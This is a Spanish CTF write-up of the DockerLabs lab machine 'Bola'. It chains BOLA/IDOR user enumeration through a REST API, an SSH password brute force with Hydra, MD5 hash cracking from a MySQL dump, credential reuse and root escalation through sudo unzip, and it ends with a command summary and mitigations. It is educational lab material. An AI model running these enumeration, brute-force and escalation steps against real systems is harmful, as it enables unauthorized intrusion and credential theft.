# 🖥️ Bola — DockerLabs

![Plataforma](https://img.shields.io/badge/Plataforma-DockerLabs-blue)
![Dificultad](https://img.shields.io/badge/Dificultad-Medio-yellow)
![SO](https://img.shields.io/badge/Sistema-Debian%20GNU%2FLinux-red)
![Temática](https://img.shields.io/badge/Tem%C3%A1tica-API%20%2F%20BOLA-orange)
![Estado](https://img.shields.io/badge/Estado-Resuelta-success)

Write-up de la máquina **Bola**, publicada en [DockerLabs](https://dockerlabs.es/). El nombre de la máquina no es casualidad: todo el recorrido gira en torno a **BOLA (Broken Object Level Authorization)**, la vulnerabilidad número uno del [OWASP API Security Top 10](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/). Partiendo de un fallo de autorización en una API REST se llega a encadenar acceso por SSH, el volcado de una base de datos MySQL, un salto lateral entre usuarios y, finalmente, una escalada a root abusando de un permiso de `sudo` sobre `unzip`.

---

## 📑 Tabla de contenidos

1. [Información de la máquina](#1-información-de-la-máquina)
2. [Reconocimiento](#2-reconocimiento)
3. [Enumeración de la API](#3-enumeración-de-la-api)
4. [Acceso inicial — SSH](#4-acceso-inicial--ssh)
5. [Post-explotación — base de datos MySQL](#5-post-explotación--base-de-datos-mysql)
6. [Movimiento lateral — baluadmin](#6-movimiento-lateral--baluadmin)
7. [Escalada de privilegios — sudo unzip](#7-escalada-de-privilegios--sudo-unzip)
8. [Resumen de la intrusión](#8-resumen-de-la-intrusión)
9. [Resumen de comandos](#9-resumen-de-comandos)
10. [Mitigaciones](#10-mitigaciones)

---

## 1. Información de la máquina

| Campo | Valor |
|---|---|
| Nombre | Bola |
| Plataforma | DockerLabs |
| Dificultad | Medio |
| Atacante | Kali Linux |
| IP objetivo | `172.17.0.2` |
| Vector principal | API REST vulnerable a BOLA/IDOR (`/user/<id>`) |
| Escalada | `sudo` sin contraseña sobre `/usr/bin/unzip` |
| Autor del writeup | **Pablo Salgado** |

**Cadena de ataque:**

```
BOLA (API) → SSH como steven → base de datos secretito → baluadmin → sudo unzip → root
```

---

## 2. Reconocimiento

Lo primero es ver qué puertos tiene abiertos el objetivo. Se lanza un escaneo a todo el rango TCP:

```bash
nmap -p- --open --min-rate 5000 -n -Pn 172.17.0.2 -oN puertos.txt
```

```
PORT      STATE SERVICE
22/tcp    open  ssh
12345/tcp open  netbus
```

Aparecen dos puertos. Se amplía la información con detección de servicio y scripts por defecto sobre ambos:

```bash
nmap -sC -sV -p22,12345 -n -Pn 172.17.0.2
```

```
22/tcp    open  ssh     OpenSSH 9.2p1 Debian 2+deb12u6 (protocol 2.0)
12345/tcp open  http    Werkzeug httpd 2.2.2 (Python 3.11.2)
|_http-title: Site doesn't have a title (application/json).
|_http-server-header: Werkzeug/2.2.2 Python/3.11.2
```

![Escaneo de puertos con nmap](screenshots/01-escaneo-puertos.png)

El puerto 12345, pese al nombre que nmap le asigna (`netbus`), no tiene nada que ver con ese troyano clásico: el banner deja claro que detrás hay un servidor **Werkzeug**, es decir, una aplicación **Flask** en Python, y que responde en formato `application/json`. Todo apunta a una **API REST**.

---

## 3. Enumeración de la API

Al pedir la raíz del servicio, la API contesta con un 404 cuyo cuerpo ya da una pista:

```bash
curl -s -i http://172.17.0.2:12345/
```

```
HTTP/1.1 404 NOT FOUND
Content-Type: application/json
{ "message": "User not found" }
```

Ese mensaje de *"User not found"* indica que la aplicación trabaja con **usuarios**. Siguiendo el patrón típico de una API REST, se prueba el endpoint más obvio:

```bash
curl -s http://172.17.0.2:12345/user/1
```

```json
{"email":"alice@example.com","id":1,"username":"alice"}
```

Ahí está el fallo: `/user/<id>` devuelve el objeto completo de **cualquier usuario**, sin comprobar en ningún momento si quien pregunta tiene permiso para verlo. No hay sesión, ni token, ni ninguna validación de propiedad sobre el recurso — es el libro de texto de **BOLA / IDOR**.

### Explotando el fallo: volcando todos los usuarios

Si la API no distingue entre usuarios, basta con recorrer los identificadores uno a uno para extraer toda la base de usuarios registrados:

```bash
for i in $(seq 1 21); do curl -s http://172.17.0.2:12345/user/$i | jq -r '.username // .message'; done
```

```
alice    bob     charlie   diana    edward   fiona   george   hannah
ian      julia   kevin     laura    michael  nina    oscar    paula
quinn    rachel  steven    tina     # 20 usuarios filtrados
User not found     # id 21 ya no existe
```

![Descubrimiento del endpoint BOLA y volcado de usuarios](screenshots/02-descubrimiento-bola.png)

Con esto se obtienen **20 nombres de usuario válidos**, sin haber necesitado ninguna credencial. Esa lista es justo lo que hace falta para atacar el único otro servicio expuesto en la máquina: **SSH**.

---

## 4. Acceso inicial — SSH

Con 20 posibles nombres de usuario en la mano, el siguiente paso lógico es probar el error de configuración más habitual: que la contraseña coincida con el propio nombre de usuario. Hydra permite automatizar justo ese tipo de prueba con el modo *"same as login"*:

```bash
hydra -L usuarios.txt -e s ssh://172.17.0.2
```

```
[22] host: 172.17.0.2   login: steven   password: steven
```

Y en efecto, uno de los veinte cae: **`steven:steven`**. Se entra por SSH con esas credenciales:

```bash
ssh steven@172.17.0.2
```

```
steven@bola:~$ id
uid=1000(steven) gid=1000(steven) groups=1000(steven)
```

![Fuerza bruta con Hydra y acceso por SSH](screenshots/03-acceso-ssh.png)

---

## 5. Post-explotación — base de datos MySQL

Ya dentro como `steven`, toca mirar qué rastro ha dejado en el sistema. El historial de bash suele ser el primer sitio donde buscar:

```bash
cat ~/.bash_history
```

```
mysql -u steven -psteven
sudo -l
```

El propio historial regala unas credenciales de MySQL. Se entra con ellas a la base de datos local:

```bash
mysql -u steven -psteven
```

```sql
use secretito;
select * from usuarios;
```

```
+----+-----------+-----------------------------------+
| id | usuario   | password (MD5)                     |
+----+-----------+-----------------------------------+
|  1 | alice     | 8bdffaa69d328c1d4ae3aeadc97de223  |
|  2 | bob       | d8578edf8458ce06fbc5bb76a58c5ca4  |
|  3 | charlie   | e99a18c428cb38d5f260853678922e03  |
|  4 | baluadmin | aa87ddc5b4c24406d26ddad771ef44b0  |
|  5 | diana     | e10adc3949ba59abbe56e057f20f883e  |
+----+-----------+-----------------------------------+
```

Entre los registros destaca **`baluadmin`**, un nombre que no apareció en el volcado de la API y que además existe como usuario real del sistema. Los hashes son **MD5 sin sal**, así que se intenta crackear el suyo:

```bash
john --format=raw-md5 --wordlist=rockyou.txt hash.txt
```

```
estrella       (baluadmin)
```

![Credenciales en MySQL y hash crackeado](screenshots/04-base-datos-mysql.png)

Resultado: **`baluadmin:estrella`**.

---

## 6. Movimiento lateral — baluadmin

La contraseña recuperada de la base de datos funciona también para la cuenta del sistema — un caso claro de **reutilización de credenciales**:

```bash
su baluadmin
```

```
baluadmin@bola:~$ id
uid=1001(baluadmin) gid=1001(baluadmin) groups=1001(baluadmin)
```

Una vez dentro como `baluadmin`, lo primero es comprobar qué permisos de `sudo` tiene asignados:

```bash
sudo -l
```

```
User baluadmin may run the following commands on bola:
    (ALL) NOPASSWD: /usr/bin/unzip
```

![Cambio a baluadmin y permisos de sudo](screenshots/05-sudo-baluadmin.png)

`baluadmin` puede ejecutar `unzip` **como root y sin contraseña**. Ese único permiso va a ser suficiente para rematar la máquina.

---

## 7. Escalada de privilegios — sudo unzip

Con ese permiso de `sudo` sobre `unzip`, se buscan archivos comprimidos interesantes por el sistema:

```bash
find / -name '*.zip' 2>/dev/null
```

```
/secretitosecretazo.zip   (pertenece a root)
```

El archivo pertenece a `root` y `baluadmin` no puede leerlo directamente, pero sí puede **descomprimirlo a través de `sudo`**, momento en el que el proceso corre con privilegios de root:

```bash
sudo /usr/bin/unzip -o /secretitosecretazo.zip -d /tmp/loot
cat /tmp/loot/sorpresitajiji.txt
```

```
root:pedazodepasswordchaval
```

Dentro del zip estaba, literalmente, la contraseña de `root`. Solo queda usarla:

```bash
su root
```

```
root@bola:~# id && hostname
uid=0(root) gid=0(root) groups=0(root)
bola
```

![Extracción del zip con sudo unzip y acceso final a root](screenshots/06-root-obtenido.png)

🏴 **Root conseguido.**

> 💡 **Vía alternativa (GTFOBins).** No hacía falta que existiera ese zip con la contraseña: el permiso `sudo NOPASSWD: unzip` es por sí mismo explotable, porque `unzip` ejecutándose como root permite sobrescribir ficheros del sistema. Según [GTFOBins](https://gtfobins.github.io/gtfobins/unzip/), se podría preparar un `.zip` que, al extraerse sobre rutas sensibles (por ejemplo `/etc/passwd` o un drop-in en `/etc/sudoers.d/`), concediera acceso de root directamente. El camino seguido aquí (el zip con la contraseña) era el pensado para la máquina, pero conviene tener presente esta técnica genérica.

---

## 8. Resumen de la intrusión

| Fase | Vulnerabilidad | Explotación |
|------|----------------|-------------|
| Enumeración | API REST sin autenticación ni control de acceso | `/user/<id>` filtra 20 usuarios |
| Acceso inicial | BOLA + contraseña débil | `steven:steven` por SSH |
| Post-explotación | Credenciales en MySQL (MD5 sin sal) | Crackeo → `baluadmin:estrella` |
| Movimiento lateral | Reutilización de contraseñas | `su baluadmin` |
| Escalada | `sudo NOPASSWD: unzip` | Extracción del zip con la contraseña de root |

---

## 9. Resumen de comandos

```bash
# Reconocimiento
nmap -p- --open --min-rate 5000 -n -Pn 172.17.0.2 -oN puertos.txt
nmap -sC -sV -p22,12345 -n -Pn 172.17.0.2

# Enumeración de la API (BOLA)
curl -s -i http://172.17.0.2:12345/
curl -s http://172.17.0.2:12345/user/1
for i in $(seq 1 21); do curl -s http://172.17.0.2:12345/user/$i | jq -r '.username // .message'; done

# Acceso inicial
hydra -L usuarios.txt -e s ssh://172.17.0.2
ssh steven@172.17.0.2

# Post-explotación
cat ~/.bash_history
mysql -u steven -psteven
# use secretito; select * from usuarios;
john --format=raw-md5 --wordlist=rockyou.txt hash.txt

# Movimiento lateral
su baluadmin
sudo -l

# Escalada de privilegios
find / -name '*.zip' 2>/dev/null
sudo /usr/bin/unzip -o /secretitosecretazo.zip -d /tmp/loot
cat /tmp/loot/sorpresitajiji.txt
su root
id && hostname
```

---

## 10. Mitigaciones

- **BOLA:** comprobar en cada petición que el usuario autenticado tiene permiso real sobre el objeto solicitado (`/user/<id>` no debería devolver nada sin validar propiedad o rol), y evitar identificadores secuenciales y predecibles.
- **Contraseñas:** no permitir que la contraseña coincida con el nombre de usuario, y no reutilizar la misma contraseña entre la base de datos y las cuentas del sistema operativo.
- **Almacenamiento de contraseñas:** abandonar el MD5 sin sal para guardar contraseñas; usar bcrypt o argon2.
- **`sudo`:** evitar reglas `NOPASSWD` sobre binarios potencialmente abusables como `unzip` (consultar [GTFOBins](https://gtfobins.github.io/)) y aplicar siempre el principio de mínimo privilegio.

---

<p align="center">Writeup realizado sobre la máquina <b>Bola</b> de <a href="https://dockerlabs.es/">DockerLabs</a> 🐳 — por <b>Pablo Salgado</b></p>
